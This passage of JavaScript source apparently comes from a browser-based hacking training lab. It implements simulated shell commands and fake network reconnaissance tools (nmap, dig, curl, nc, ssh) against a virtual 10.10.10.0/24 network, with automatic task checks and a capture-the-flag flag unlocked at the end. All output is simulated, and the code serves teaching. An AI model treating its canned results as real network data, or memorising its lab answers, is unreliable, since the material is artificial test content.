          if (!wL && !wW && !wC) return ok(lCnt + " " + wW + " " + cCnt + (wFiles[0] ? " " + wFiles[0] : "") + "\n").out ? ok(lCnt + " " + wCnt + " " + cCnt + (wFiles[0] ? " " + wFiles[0] : "") + "\n") : ok("");
          var parts = [];
          if (wL) parts.push(lCnt); if (wW) parts.push(wCnt); if (wC) parts.push(cCnt);
          return ok(parts.join(" ") + (wFiles[0] ? " " + wFiles[0] : "") + "\n");
        }
        case "grep":
        case "egrep": {
          var ic = false, ln = false, inv = false, cnt = false, recG = false, only = false, posArgs = [];
          args.forEach(function (a) {
            if (a[0] === "-" && a.length > 1 && a !== "-") {
              if (a.indexOf("i") >= 0) ic = true;
              if (a.indexOf("n") >= 0) ln = true;
              if (a.indexOf("v") >= 0) inv = true;
              if (a.indexOf("c") >= 0) cnt = true;
              if (a.indexOf("r") >= 0 || a.indexOf("R") >= 0) recG = true;
              if (a.indexOf("o") >= 0) only = true;
            } else posArgs.push(a);
          });
          if (!posArgs.length) return fail("grep: missing pattern");
          var pat = posArgs.shift(), rx;
          try { rx = new RegExp(pat, ic ? "gi" : "g"); }
          catch (e) { rx = new RegExp(pat.replace(/[.*+?^${}()|[\]\\]/g, "\\$&"), ic ? "gi" : "g"); }
          var gRes = [], showName = posArgs.length > 1 || recG;
          function scanText(name, content) {
            var ls = content.replace(/\n$/, "").split("\n"), hits = 0;
            ls.forEach(function (line, i) {
              rx.lastIndex = 0;
              var m = line.match(rx);
              var matched = Boolean(m);
              if (inv ? !matched : matched) {
                hits++;
                if (!cnt) {
                  if (only && m) m.forEach(function (mv) { gRes.push((showName ? name + ":" : "") + mv); });
                  else gRes.push((showName ? name + ":" : "") + (ln ? (i + 1) + ":" : "") + line);
                }
              }
            });
            if (cnt) gRes.push((showName ? name + ":" : "") + hits);
          }
          function walkG(absP, disp) {
            var n = getNode(vfs, absP, true);
            if (!n) { gRes.push("grep: " + disp + ": No such file or directory"); return; }
            if (n.type === "dir") {
              if (!recG) { gRes.push("grep: " + disp + ": Is a directory"); return; }
              Object.keys(n.children).sort().forEach(function (k) { walkG((absP === "/" ? "/" : absP + "/") + k, disp.replace(/\/$/, "") + "/" + k); });
            } else if (canRead(user, n)) scanText(disp, n.content || "");
          }
          if (!posArgs.length) scanText("(stdin)", stdin);
          else posArgs.forEach(function (p) { walkG(normPath(cwd, p), p); });
          return ok(gRes.join("\n") + (gRes.length ? "\n" : ""));
        }
        case "find": {
          var fp = ".", namePat = null, iName = false, fType = null, permF = null, emptyF = false;
          var fi = 0;
          if (args[0] && args[0][0] !== "-") { fp = args[0]; fi = 1; }
          while (fi < args.length) {
            var tk = args[fi++];
            if (tk === "-name" && args[fi]) { namePat = args[fi++]; iName = false; }
            else if (tk === "-iname" && args[fi]) { namePat = args[fi++]; iName = true; }
            else if (tk === "-type" && args[fi]) fType = args[fi++];
            else if (tk === "-perm" && args[fi]) permF = parseInt(args[fi++], 8);
            else if (tk === "-empty") emptyF = true;
          }
          var fAbs = normPath(cwd, fp), fRoot = getNode(vfs, fAbs, true);
          if (!fRoot) return fail("find: '" + fp + "': No such file or directory");
          var nRx = namePat ? new RegExp("^" + namePat.replace(/[.+^${}()|[\]\\]/g, "\\$&").replace(/\*/g, ".*").replace(/\?/g, ".") + "$", iName ? "i" : "") : null;
          var found = [];
          function walkF(n, disp) {
            var nm = disp === "/" ? "/" : disp.split("/").pop();
            var okT = !fType || (fType === "f" && n.type === "file") || (fType === "d" && n.type === "dir") || (fType === "l" && n.type === "link");
            var okN = !nRx || nRx.test(nm);
            var okP = permF == null || (n.perms & 0o777) === permF;
            var okE = !emptyF || (n.type === "file" ? !n.content : (n.type === "dir" && !Object.keys(n.children).length));
            if (okT && okN && okP && okE) found.push(disp);
            if (n.type === "dir") {
              Object.keys(n.children).sort().forEach(function (k) {
                var nxt = disp === "/" ? "/" + k : disp.replace(/\/$/, "") + "/" + k;
                walkF(n.children[k], nxt);
              });
            }
          }
          walkF(fRoot, fp);
          return ok(found.join("\n") + (found.length ? "\n" : ""));
        }
        case "sort": {
          var revS = false, numS = false, uniqS = false, sf = [];
          args.forEach(function (a) {
            if (a[0] === "-" && a.length > 1) { if (a.indexOf("r") >= 0) revS = true; if (a.indexOf("n") >= 0) numS = true; if (a.indexOf("u") >= 0) uniqS = true; }
            else sf.push(a);
          });
          var sd = sf.length ? readArgFile(sf[0]) : { data: stdin };
          if (sd.err) return fail(sd.err);
          var sls = sd.data.replace(/\n$/, "").split("\n");
          sls.sort(function (a, b) {
            var r = numS ? (parseFloat(a) || 0) - (parseFloat(b) || 0) : (a < b ? -1 : a > b ? 1 : 0);
            return revS ? -r : r;
          });
          if (uniqS) sls = sls.filter(function (v, i) { return i === 0 || v !== sls[i - 1]; });
          return ok(sls.join("\n") + "\n");
        }
        case "uniq": {
          var uC = false, uD = false, uf = [];
          args.forEach(function (a) { if (a === "-c") uC = true; else if (a === "-d") uD = true; else uf.push(a); });
          var ud = uf.length ? readArgFile(uf[0]) : { data: stdin };
          if (ud.err) return fail(ud.err);
          var uls = ud.data.replace(/\n$/, "").split("\n"), outU = [], i2 = 0;
          while (i2 < uls.length) {
            var cur = uls[i2], cnt2 = 1;
            while (i2 + cnt2 < uls.length && uls[i2 + cnt2] === cur) cnt2++;
            if (!uD || cnt2 > 1) outU.push(uC ? String(cnt2).padStart(7) + " " + cur : cur);
            i2 += cnt2;
          }
          return ok(outU.join("\n") + "\n");
        }
        case "cut": {
          var delim = "\t", fSpec = "1", cf = [];
          for (var cui = 0; cui < args.length; cui++) {
            if (args[cui] === "-d" && args[cui + 1]) delim = args[++cui];
            else if (args[cui].indexOf("-d") === 0 && args[cui].length > 2) delim = args[cui].slice(2);
            else if (args[cui] === "-f" && args[cui + 1]) fSpec = args[++cui];
            else if (args[cui].indexOf("-f") === 0 && args[cui].length > 2) fSpec = args[cui].slice(2);
            else cf.push(args[cui]);
          }
          var cd2 = cf.length ? readArgFile(cf[0]) : { data: stdin };
          if (cd2.err) return fail(cd2.err);
          var idxs = fSpec.split(",").map(function (x) { return Math.max(0, (parseInt(x, 10) || 1) - 1); });
          return ok(cd2.data.replace(/\n$/, "").split("\n").map(function (ln) {
            var cols = ln.split(delim);
            return idxs.map(function (k) { return cols[k] || ""; }).join(delim);
          }).join("\n") + "\n");
        }
        case "tr": {
          var delM = args[0] === "-d", trA = delM ? args.slice(1) : args;
          var s1 = trA[0] || "", s2 = trA[1] || "";
          if (delM) return ok(stdin.split("").filter(function (c) { return s1.indexOf(c) < 0; }).join(""));
          function exp(x) { return x.replace(/a-z/g, "abcdefghijklmnopqrstuvwxyz").replace(/A-Z/g, "ABCDEFGHIJKLMNOPQRSTUVWXYZ").replace(/0-9/g, "0123456789"); }
          var e1 = exp(s1), e2 = exp(s2);
          return ok(stdin.split("").map(function (c) { var ix = e1.indexOf(c); return ix >= 0 ? (e2[ix] || e2[e2.length - 1] || "") : c; }).join(""));
        }
        case "sed": {
          var expr = args[0] || "", sf2 = args[1];
          var sd2 = sf2 ? readArgFile(sf2) : { data: stdin };
          if (sd2.err) return fail(sd2.err);
          var mS = expr.match(/^s(.)(.+?)\1(.*?)\1([gi]*)$/);
          if (!mS) return fail("sed: supports s/old/new/[gi]");
          return ok(sd2.data.replace(new RegExp(mS[2], mS[4] || ""), mS[3]));
        }
        case "awk": {
          var fs = null, prog = "", af = null;
          for (var ai = 0; ai < args.length; ai++) {
            if (args[ai] === "-F" && args[ai + 1]) fs = args[++ai];
            else if (!prog) prog = args[ai];
            else af = args[ai];
          }
          var ad = af ? readArgFile(af) : { data: stdin };
          if (ad.err) return fail(ad.err);
          var mA = prog.match(/print\s+(.+)\}/i);
          if (!mA) return fail("awk: supports '{print $N}' subset");
          var exprs = mA[1].split(",").map(function (x) { return x.trim(); });
          return ok(ad.data.replace(/\n$/, "").split("\n").map(function (ln) {
            var cols = fs ? ln.split(fs) : ln.trim().split(/\s+/);
            return exprs.map(function (ex) {
              if (ex === "$0") return ln;
              var fm = ex.match(/^\$(\d+)$/);
              return fm ? (cols[parseInt(fm[1], 10) - 1] || "") : ex.replace(/^["']|["']$/g, "");
            }).join(" ");
          }).join("\n") + "\n");
        }
        case "diff": {
          if (args.length < 2) return fail("diff: need 2 files");
          var da = readArgFile(args[0]), db = readArgFile(args[1]);
          if (da.err) return fail(da.err); if (db.err) return fail(db.err);
          var aL = da.data.replace(/\n$/, "").split("\n"), bL = db.data.replace(/\n$/, "").split("\n"), mx = Math.max(aL.length, bL.length), dfOut = [];
          for (var di = 0; di < mx; di++) {
            if (aL[di] !== bL[di]) {
              if (aL[di] !== undefined) dfOut.push("< " + aL[di]);
              if (bL[di] !== undefined) dfOut.push("> " + bL[di]);
            }
          }
          return ok(dfOut.join("\n") + (dfOut.length ? "\n" : ""));
        }
        case "strings": {
          var sR = args.length ? readArgFile(args[0]) : { data: stdin };
          if (sR.err) return fail(sR.err);
          var ms = sR.data.match(/[ -~]{4,}/g) || [];
          return ok(ms.join("\n") + (ms.length ? "\n" : ""));
        }
        case "tee": {
          var app = args[0] === "-a", tf = app ? args[1] : args[0];
          if (tf) writeFileVFS(vfs, user, normPath(cwd, tf), stdin, app);
          persistFS(); return ok(stdin);
        }
        case "base64": {
          var dec = args[0] === "-d" || args[0] === "--decode";
          var bf = dec ? args[1] : args[0];
          var bd = bf ? readArgFile(bf) : { data: stdin };
          if (bd.err) return fail(bd.err);
          try { return ok(dec ? b64dec(bd.data) : b64enc(bd.data) + "\n"); }
          catch (e) { return fail("base64: invalid input"); }
        }
        case "base32": {
          var ABC = "ABCDEFGHIJKLMNOPQRSTUVWXYZ234567", d32 = args[0] === "-d", f32 = d32 ? args[1] : args[0];
          var r32 = f32 ? readArgFile(f32) : { data: stdin }; if (r32.err) return fail(r32.err);
          if (d32) {
            var bs = "";
            r32.data.toUpperCase().replace(/[\s=]/g, "").split("").forEach(function (c) { var ix = ABC.indexOf(c); if (ix >= 0) bs += ix.toString(2).padStart(5, "0"); });
            var u8 = []; for (var q = 0; q + 8 <= bs.length; q += 8) u8.push(parseInt(bs.slice(q, q + 8), 2));
            return ok(TD.decode(new Uint8Array(u8)));
          }
          var bb = "", en = ""; TE.encode(r32.data).forEach(function (x) { bb += x.toString(2).padStart(8, "0"); });
          while (bb.length % 5) bb += "0";
          for (var w = 0; w < bb.length; w += 5) en += ABC[parseInt(bb.slice(w, w + 5), 2)];
          while (en.length % 8) en += "=";
          return ok(en + "\n");
        }
        case "rot13": {
          var rr = args.length ? readArgFile(args[0]) : { data: stdin };
          if (rr.err) return fail(rr.err);
          return ok(rot13(rr.data));
        }
        case "xxd":
        case "hexdump": {
          var xd = args.filter(function (x) { return x[0] !== "-"; })[0];
          var xr = xd ? readArgFile(xd) : { data: stdin };
          if (xr.err) return fail(xr.err);
          var bytes = TE.encode(xr.data), outX = [];
          for (var xi = 0; xi < bytes.length; xi += 16) {
            var ch = bytes.slice(xi, xi + 16), hx = Array.from(ch, function (b) { return ("0" + b.toString(16)).slice(-2); }).join(" ");
            var asc = Array.from(ch, function (b) { return b >= 32 && b <= 126 ? String.fromCharCode(b) : "."; }).join("");
            outX.push(xi.toString(16).padStart(8, "0") + ": " + hx.padEnd(47) + "  " + asc);
          }
          return ok(outX.join("\n") + "\n");
        }
        case "md5sum":
        case "sha256sum": {
          var hf = args[0], hr = hf ? readArgFile(hf) : { data: stdin };
          if (hr.err) return fail(hr.err);
          var h = cmd === "md5sum" ? md5Hex(hr.data) : sha256Hex(hr.data);
          return ok(h + "  " + (hf || "-") + "\n");
        }
        case "tar": {
          var fC = false, fX = false, fT = false, fV = false, arch = "", items = [];
          for (var tri = 0; tri < args.length; tri++) {
            var ta = args[tri];
            if (ta[0] === "-" && ta.length > 1) {
              if (ta.indexOf("c") >= 0) fC = true;
              if (ta.indexOf("x") >= 0) fX = true;
              if (ta.indexOf("t") >= 0) fT = true;
              if (ta.indexOf("v") >= 0) fV = true;
              if (ta.indexOf("f") >= 0 && args[tri + 1]) arch = args[++tri];
            } else if (!arch) arch = ta;
            else items.push(ta);
          }
          if (!arch) return fail("tar: missing -f ARCHIVE");
          if (fC) {
            var bundle = {};
            items.forEach(function (it) { var nd = getNode(vfs, normPath(cwd, it), true); if (nd) bundle[it] = clone(nd); });
            var errW = writeFileVFS(vfs, user, normPath(cwd, arch), "BSVFS-TAR-v1\n" + JSON.stringify(bundle), false);
            if (errW) return fail("tar: " + errW);
            persistFS();
            return ok(fV ? Object.keys(bundle).join("\n") + "\n" : "");
          }
          var arcR = readArgFile(arch); if (arcR.err) return fail(arcR.err);
          if (arcR.data.indexOf("BSVFS-TAR-v1\n") !== 0) return fail("tar: unrecognized archive format");
          var bObj = JSON.parse(arcR.data.slice(13));
          if (fT) return ok(Object.keys(bObj).join("\n") + "\n");
          if (fX) {
            Object.keys(bObj).forEach(function (k) {
              var dp2 = normPath(cwd, k), pr2 = getParent(vfs, dp2);
              if (pr2.parent) pr2.parent.children[pr2.name] = clone(bObj[k]);
            });
            persistFS(); return ok(fV ? Object.keys(bObj).join("\n") + "\n" : "");
          }
          return fail("tar: specify -c, -x, or -t");
        }
        case "gzip":
        case "zip": {
          var zf = args[args.length - 1]; if (!zf) return fail(cmd + ": missing file");
          var zr = readArgFile(zf); if (zr.err) return fail(zr.err);
          var zOut = zf + (cmd === "gzip" ? ".gz" : ".zip");
          writeFileVFS(vfs, user, normPath(cwd, zOut), "BSVFS-Z-v1\n" + b64enc(zr.data), false);
          if (cmd === "gzip") { var pZ = getParent(vfs, normPath(cwd, zf)); if (pZ.parent) delete pZ.parent.children[pZ.name]; }
          persistFS(); return ok("created " + zOut + "\n");
        }
        case "gunzip":
        case "unzip": {
          var uf2 = args[0]; if (!uf2) return fail(cmd + ": missing archive");
          var ur = readArgFile(uf2); if (ur.err) return fail(ur.err);
          if (ur.data.indexOf("BSVFS-Z-v1\n") !== 0) return fail(cmd + ": invalid virtual archive");
          var orig = uf2.replace(/\.(gz|zip)$/i, "") || (uf2 + ".out");
          writeFileVFS(vfs, user, normPath(cwd, orig), b64dec(ur.data.slice(11)), false);
          if (cmd === "gunzip") { var pU = getParent(vfs, normPath(cwd, uf2)); if (pU.parent) delete pU.parent.children[pU.name]; }
          persistFS(); return ok("extracted " + orig + "\n");
        }
        case "sudo": {
          if (args[0] === "-l") return ok("Matching Defaults entries for agent on blackstroke:\n  (simulated lab sandbox — root commands run safely in VFS only)\n");
          if (!args.length) return fail("usage: sudo <command>");
          var savedU = user; user = "root";
          var resS = execCmd(args[0], args.slice(1).map(function (v) { return { val: v, quoted: false }; }), stdin, args.join(" "));
          user = savedU; return resS;
        }
        case "su": user = args[0] === "root" ? "root" : "agent"; env.USER = user; updatePrompt(); return ok("");
        case "exit":
          if (remoteMode) { remoteMode = null; user = "agent"; hostName = "blackstroke"; cwd = "/home/agent"; env.HOME = "/home/agent"; updatePrompt(); return ok("Connection to dev.target.lab closed.\n"); }
          if (user === "root") { user = "agent"; updatePrompt(); return ok("logout\n"); }
          return ok("Use Reset Lab or switch tabs to leave.\n");

        /* ---------- Virtual Lab Network Suite (10.10.10.0/24) ---------- */
        case "ip":
          return ok("1: lo: <LOOPBACK,UP> mtu 65536\n    inet 127.0.0.1/8 scope host lo\n2: eth0: <BROADCAST,MULTICAST,UP> mtu 1500\n    inet " + (remoteMode ? remoteMode.ip : "10.10.10.100") + "/24 brd 10.10.10.255 scope global eth0\n    default via 10.10.10.1 dev eth0\n");
        case "ifconfig":
          return ok("eth0: flags=4163<UP,BROADCAST,RUNNING>\n        inet " + (remoteMode ? remoteMode.ip : "10.10.10.100") + "  netmask 255.255.255.0  broadcast 10.10.10.255\n");
        case "route": return ok("Kernel IP routing table\nDestination     Gateway         Genmask         Iface\n0.0.0.0         10.10.10.1      0.0.0.0         eth0\n10.10.10.0      0.0.0.0         255.255.255.0   eth0\n");
        case "arp": return ok("? (10.10.10.1) at 52:54:00:ab:cd:01 [ether] on eth0\n? (10.10.10.5) at 52:54:00:ab:cd:05 [ether] on eth0\n? (10.10.10.20) at 52:54:00:ab:cd:20 [ether] on eth0\n");
        case "ss":
        case "netstat": return ok("Netid  State   Local Address:Port   Peer Address:Port  Process\ntcp    LISTEN  0.0.0.0:22           0.0.0.0:*            sshd\n(Lab VLAN targets: 10.10.10.5, 10.10.10.20)\n");
        case "traceroute": {
          var th = args[0] || "10.10.10.5", tip = resolveHost(th);
          if (!tip) return ok("traceroute to " + th + ": Name or service not known (try target.lab or 10.10.10.5)\n");
          return ok("traceroute to " + th + " (" + tip + "), 30 hops max\n 1  10.10.10.1 (10.10.10.1)  1.12 ms  1.05 ms\n 2  " + tip + " (" + tip + ")  " + LAB_NET.hosts[tip].rtt + " ms  " + (LAB_NET.hosts[tip].rtt + 0.4).toFixed(1) + " ms\n");
        }
        case "ping": {
          var count = 4, targetP = "";
          for (var pgi = 0; pgi < args.length; pgi++) {
            if (args[pgi] === "-c" && args[pgi + 1]) count = Math.min(6, Math.max(1, parseInt(args[++pgi], 10) || 4));
            else if (args[pgi][0] !== "-") targetP = args[pgi];
          }
          if (!targetP) return fail("ping: usage error: Destination address required");
          var ipP = resolveHost(targetP);
          if (!ipP) return fail("PING " + targetP + ": 56 data bytes\n--- " + targetP + " ping statistics ---\n" + count + " packets transmitted, 0 received, 100% packet loss (simulated Lab VLAN only knows 10.10.10.1/5/20, 127.0.0.1)");
          var hObj = LAB_NET.hosts[ipP], pOut = ["PING " + targetP + " (" + ipP + ") 56(84) bytes of data."];
          for (var seq = 1; seq <= count; seq++) {
            pOut.push("64 bytes from " + ipP + ": icmp_seq=" + seq + " ttl=" + hObj.ttl + " time=" + (hObj.rtt + seq * 0.2).toFixed(2) + " ms");
          }
          pOut.push("", "--- " + targetP + " ping statistics ---", count + " packets transmitted, " + count + " received, 0% packet loss", "rtt min/avg/max = " + hObj.rtt.toFixed(2) + "/" + (hObj.rtt + 0.3).toFixed(2) + "/" + (hObj.rtt + count * 0.2).toFixed(2) + " ms");
          return ok(pOut.join("\n") + "\n");
        }
        case "nmap": {
          var sV = false, sO = false, pSpec = "", outFile = "", targetsN = [];
          for (var ni = 0; ni < args.length; ni++) {
            var na = args[ni];
            if (na === "-sV" || na === "-A" || na === "-sC") { sV = true; if (na === "-A") sO = true; }
            else if (na === "-O") sO = true;
            else if (na === "-p-" ) pSpec = "all";
            else if (na === "-p" && args[ni + 1]) pSpec = args[++ni];
            else if (na === "-oN" && args[ni + 1]) outFile = args[++ni];
            else if (na[0] === "-") continue;
            else targetsN.push(na);
          }
          if (!targetsN.length) return fail("nmap: WARNING: No targets specified (try 10.10.10.5 or target.lab)");
          var nmLines = ["Starting Nmap 7.95 (BlackStroke Virtual Lab VLAN Simulator)"];
          targetsN.forEach(function (tg) {
            var nIp = resolveHost(tg);
            if (!nIp) { nmLines.push("Failed to resolve \"" + tg + "\". (Lab targets: 10.10.10.1, 10.10.10.5, 10.10.10.20)"); return; }
            var nh = LAB_NET.hosts[nIp];
            nmLines.push("Nmap scan report for " + (nh.name || nIp) + " (" + nIp + ")", "Host is up (" + (nh.rtt / 1000).toFixed(4) + "s latency).");
            nmLines.push("PORT      STATE    SERVICE" + (sV ? "     VERSION" : ""));
            Object.keys(nh.ports).map(Number).sort(function (a, b) { return a - b; }).forEach(function (pt) {
              if (pSpec && pSpec !== "all" && pSpec.split(",").indexOf(String(pt)) < 0) return;
              var pi3 = nh.ports[pt];
              nmLines.push((pt + "/tcp").padEnd(10) + pi3.state.padEnd(9) + pi3.svc.padEnd(12) + (sV ? pi3.ver : ""));
            });
            if (sO) nmLines.push("OS details: " + nh.os);
            nmLines.push("");
          });
          nmLines.push("Nmap done: " + targetsN.length + " target(s) scanned in 0.42 seconds (simulated).");
          var nmTxt = nmLines.join("\n") + "\n";
          if (outFile) { writeFileVFS(vfs, user, normPath(cwd, outFile), nmTxt, false); persistFS(); }
          return ok(nmTxt);
        }
        case "dig":
        case "nslookup":
        case "host": {
          var qDom = "", qType = "A", shortM = false;
          args.forEach(function (a) {
            if (a === "+short") shortM = true;
            else if (/^(A|TXT|MX|NS|CNAME|ANY|AXFR)$/i.test(a)) qType = a.toUpperCase();
            else if (a[0] !== "@" && a[0] !== "-") qDom = a.toLowerCase().replace(/\.$/, "");
          });
          if (!qDom) return fail(cmd + ": specify domain (try target.lab or dev.target.lab)");
          var recD = LAB_NET.dns[qDom];
          if (!recD) return fail(cmd + ": " + qDom + ": NXDOMAIN (Lab DNS knows target.lab, dev.target.lab, gateway.lab)");
          var types = qType === "ANY" || qType === "AXFR" ? Object.keys(recD) : [qType];
          var answers = [];
          types.forEach(function (tp) { (recD[tp] || []).forEach(function (v) { answers.push(shortM ? v : (qDom + ".\t300\tIN\t" + tp + "\t" + v)); }); });
          if (!answers.length) return ok("; No " + qType + " record for " + qDom + "\n");
          return ok((shortM ? "" : ";; ANSWER SECTION (Lab DNS 10.10.10.1):\n") + answers.join("\n") + "\n");
        }
        case "whois": return ok("Domain: " + (args[0] || "target.lab") + "\nRegistrar: BlackStroke Virtual Lab NIC\nSubnet: 10.10.10.0/24 (isolated browser simulation)\n");
        case "curl":
        case "wget": {
          var hdrOnly = false, incHdr = false, saveAs = "", url = "";
          for (var cli = 0; cli < args.length; cli++) {
            var ca2 = args[cli];
            if (ca2 === "-I" || ca2 === "--head") hdrOnly = true;
            else if (ca2 === "-i" || ca2 === "--include") incHdr = true;
            else if ((ca2 === "-o" || ca2 === "-O") && args[cli + 1]) saveAs = args[++cli];
            else if (ca2[0] === "-") continue;
            else url = ca2;
          }
          if (!url) return fail(cmd + ": missing URL (try http://10.10.10.5/robots.txt)");
          if (url.indexOf("://") < 0) url = "http://" + url;
          var um = url.match(/^https?:\/\/([^/:]+)(?::(\d+))?(\/.*)?$/i);
          if (!um) return fail(cmd + ": invalid URL");
          var hIp = resolveHost(um[1]), hPort = parseInt(um[2], 10) || 80, hPath = um[3] || "/";
          var hostD = hIp && LAB_NET.hosts[hIp];
          var resp = hostD && hostD.http && hostD.http[hPort] && hostD.http[hPort][hPath];
          if (!resp) return fail(cmd + ": 404 Not Found or unreachable in Lab VLAN (try http://10.10.10.5/ or /robots.txt)");
          var hdrLines = ["HTTP/1.1 " + resp.status];
          Object.keys(resp.headers).forEach(function (k) { hdrLines.push(k + ": " + resp.headers[k]); });
          var body = hdrOnly ? (hdrLines.join("\n") + "\n") : ((incHdr ? hdrLines.join("\n") + "\n\n" : "") + resp.body);
          if (cmd === "wget" || saveAs) {
            var fnW = saveAs || (hPath.replace(/\/+$/, "").split("/").pop() || "index.html");
            writeFileVFS(vfs, user, normPath(cwd, fnW), resp.body, false); persistFS();
            return ok("Saved '" + fnW + "' (" + resp.body.length + " bytes)\n" + (cmd === "wget" ? "" : body));
          }
          return ok(body);
        }
        case "nc":
        case "netcat": {
          var nhHost = args[0], nhPort = parseInt(args[1], 10);
          var nIp2 = resolveHost(nhHost), nhO = nIp2 && LAB_NET.hosts[nIp2];
          var ptO = nhO && nhO.ports[nhPort];
          if (!ptO || ptO.state !== "open") return fail("nc: connect to " + nhHost + " port " + (nhPort || "?") + " failed: Connection refused/filtered");
          return ok((ptO.banner || ("Connected to " + nhHost + " (" + ptO.svc + ")")) + (stdin ? "\n[echoed] " + stdin : "\n"));
        }
        case "ssh": {
          var sp2 = (args[0] || "").split("@"), sUser = sp2.length === 2 ? sp2[0] : "agent", sHost = sp2.length === 2 ? sp2[1] : sp2[0];
          var sIp = resolveHost(sHost), sObj = sIp && LAB_NET.hosts[sIp];
          if (!sObj || !sObj.ports[22] || sObj.ports[22].state !== "open") return fail("ssh: connect to host " + sHost + " port 22: Connection refused");
          if (sObj.sshCreds && sObj.sshCreds[sUser]) {
            remoteMode = { host: sObj.name, ip: sIp, user: sUser, home: "/home/agent" };
            user = sUser; hostName = sObj.name; updatePrompt();
            return ok("Simulated SSH connected to " + sObj.name + " (" + sIp + ") [demo password accepted].\nType 'exit' to disconnect.\n");
          }
          return ok(sObj.ports[22].banner + "\nPermission denied (publickey/password). Hint: check 'dig dev.target.lab TXT' for demo SSH creds.\n");
        }
        default:
          return fail(cmd + ": command not found (type 'commands' to see all 65+ built-in commands)", 127);
      }
    }

    function executeLine(rawInput) {
      var line = rawInput.trim();
      printLine('<span class="bs-tl-prompt">' + escHtml(user + "@" + hostName) + '</span>:<span class="bs-tl-path">' + escHtml(displayPath()) + '</span>' + (user === "root" ? "#" : "$") + " " + escHtml(line));
      if (!line) return;
      history.push(line); histIdx = history.length;

      var stmts = splitStatements(line);
      var lastCode = 0;

      for (var si = 0; si < stmts.length; si++) {
        var st = stmts[si];
        var pipes = splitTop(st.raw, "|");
        var stdin = "", usedCmds = [], firstCmd = "", firstArgs = [], finalOut = "", finalErr = "", failed = false;

        for (var pi = 0; pi < pipes.length; pi++) {
          var seg = pipes[pi].trim();
          var toks = tokenize(seg, env);
          if (!toks.length) continue;

          /* Alias expansion on leading token */
          if (!toks[0].quoted && aliases[toks[0].val]) {
            var expanded = tokenize(aliases[toks[0].val], env);
            toks = expanded.concat(toks.slice(1));
          }

          /* Extract redirections */
          var cmdToks = [], outRedir = null, outAppend = false, inFile = null;
          for (var ti = 0; ti < toks.length; ti++) {
            var t = toks[ti];
            if (t.op && (t.val === "2>" || t.val === "2>&1")) { if (t.val === "2>") ti++; continue; }
            if (t.op && (t.val === ">" || t.val === ">>")) { outAppend = t.val === ">>"; outRedir = toks[++ti] && toks[ti].val; continue; }
            if (t.op && t.val === "<") { inFile = toks[++ti] && toks[ti].val; continue; }
            cmdToks.push(t);
          }
          if (!cmdToks.length) continue;

          if (inFile) {
            var inf = getNode(vfs, normPath(cwd, inFile), true);
            if (!inf || inf.type === "dir") { finalErr = inFile + ": No such file or directory"; lastCode = 1; failed = true; break; }
            stdin = inf.content || "";
          }

          var cName = cmdToks[0].val, cArgs = cmdToks.slice(1);
          usedCmds.push(cName);
          if (pi === 0) { firstCmd = cName; firstArgs = cArgs.map(function (x) { return x.val; }); }

          var res = execCmd(cName, cArgs, stdin, seg);
          lastCode = res.code || 0; env["?"] = String(lastCode);
          if (res.err) { finalErr = res.err; }
          stdin = res.out || "";
          finalOut = res.out || "";

          if (outRedir) {
            var wErr = writeFileVFS(vfs, user, normPath(cwd, outRedir), finalOut, outAppend);
            if (wErr) { finalErr = outRedir + ": " + wErr; lastCode = 1; }
            else { persistFS(); finalOut = ""; stdin = ""; }
          }
          if (lastCode !== 0 && res.err) { failed = true; break; }
        }

        /* Auto-check lab tasks first so flags stay hidden until ALL tasks are done */
        var wasAllDone = isLabAllDone(currentLab);
        var completedMsgs = [];
        var changed = false;
        if (currentLab.tasks.length) {
          if (!state.done[currentLab.id]) state.done[currentLab.id] = {};
          var ctx = {
            cmd: firstCmd,
            args: firstArgs,
            usedCmds: usedCmds,
            raw: st.raw,
            out: finalOut,
            cwd: cwd,
            root: vfs
          };
          currentLab.tasks.forEach(function (task) {
            if (!state.done[currentLab.id][task.id]) {
              try {
                if (task.check(ctx)) {
                  state.done[currentLab.id][task.id] = true;
                  changed = true;
                  completedMsgs.push(task.cmd);
                }
              } catch (e) {}
            }
          });
        }
        var nowAllDone = isLabAllDone(currentLab);
        var dispOut = (currentLab.flag && currentLab.tasks.length > 0 && !nowAllDone) ? maskFlags(finalOut, currentLab) : finalOut;
        if (dispOut) printText(dispOut);
        if (finalErr) printText(finalErr, "bs-tl-err");
        completedMsgs.forEach(function (cmdTxt) {
          printLine("&#10003; TASK COMPLETED: " + escHtml(cmdTxt), "bs-tl-ok");
        });
        if (changed) {
          saveState(state);
          if (!wasAllDone && nowAllDone && currentLab.flag) {
            printLine("&#9733; ALL " + currentLab.tasks.length + "/" + currentLab.tasks.length + " TASKS COMPLETE — FLAG UNLOCKED: " + escHtml(currentLab.flag), "bs-tl-sys");
          }
          renderUI();
        }

        updatePrompt();
        if (st.op === "&&" && failed) break;
      }
    }

    /* Autocomplete (Tab) */
    function tabComplete() {
      var val = termIn.value, lastSp = val.lastIndexOf(" ");
      var prefix = lastSp < 0 ? val : val.slice(lastSp + 1);
      if (lastSp < 0) {
        var allCmds = []; CMD_CATALOG.forEach(function (g) { g.cmds.forEach(function (c) { allCmds.push(c); }); });
        var hits = allCmds.filter(function (c) { return c.indexOf(prefix) === 0; });
        if (hits.length === 1) termIn.value = hits[0] + " ";
        else if (hits.length > 1) printText(hits.join("  "), "bs-tl-dim");
      } else {
        var sl = prefix.lastIndexOf("/"), dirPart = sl >= 0 ? prefix.slice(0, sl + 1) : "", namePart = sl >= 0 ? prefix.slice(sl + 1) : prefix;
        var dn = getNode(vfs, normPath(cwd, dirPart || "."), true);
        if (!dn || dn.type !== "dir") return;
        var m = Object.keys(dn.children).filter(function (k) { return k.indexOf(namePart) === 0; }).sort();
        if (m.length === 1) {
          var tail = dn.children[m[0]].type === "dir" ? "/" : " ";
          termIn.value = val.slice(0, lastSp + 1) + dirPart + m[0] + tail;
        } else if (m.length > 1) printText(m.join("  "), "bs-tl-dim");
      }
    }

    /* Event Listeners */
    roomsEl.addEventListener("click", function (e) {
      var b = e.target.closest("[data-room]"); if (!b) return;
      var lb = LABS.find(function (l) { return l.id === b.getAttribute("data-room"); });
      if (lb) openLab(lb, false);
    });
    document.getElementById("bs-lab-reset").addEventListener("click", function () {
      openLab(currentLab, true);
      printLine("[RESET] Workspace & prerequisites restored to clean starting state.", "bs-tl-sys");
    });
    document.getElementById("bs-task-list").addEventListener("click", function (e) {
      var hb = e.target.closest("[data-hint-btn]"); if (!hb) return;
      var el = document.getElementById("bs-hint-" + hb.getAttribute("data-hint-btn"));
      if (el) el.classList.toggle("is-open");
    });
    document.getElementById("bs-flag-sub").addEventListener("click", function () {
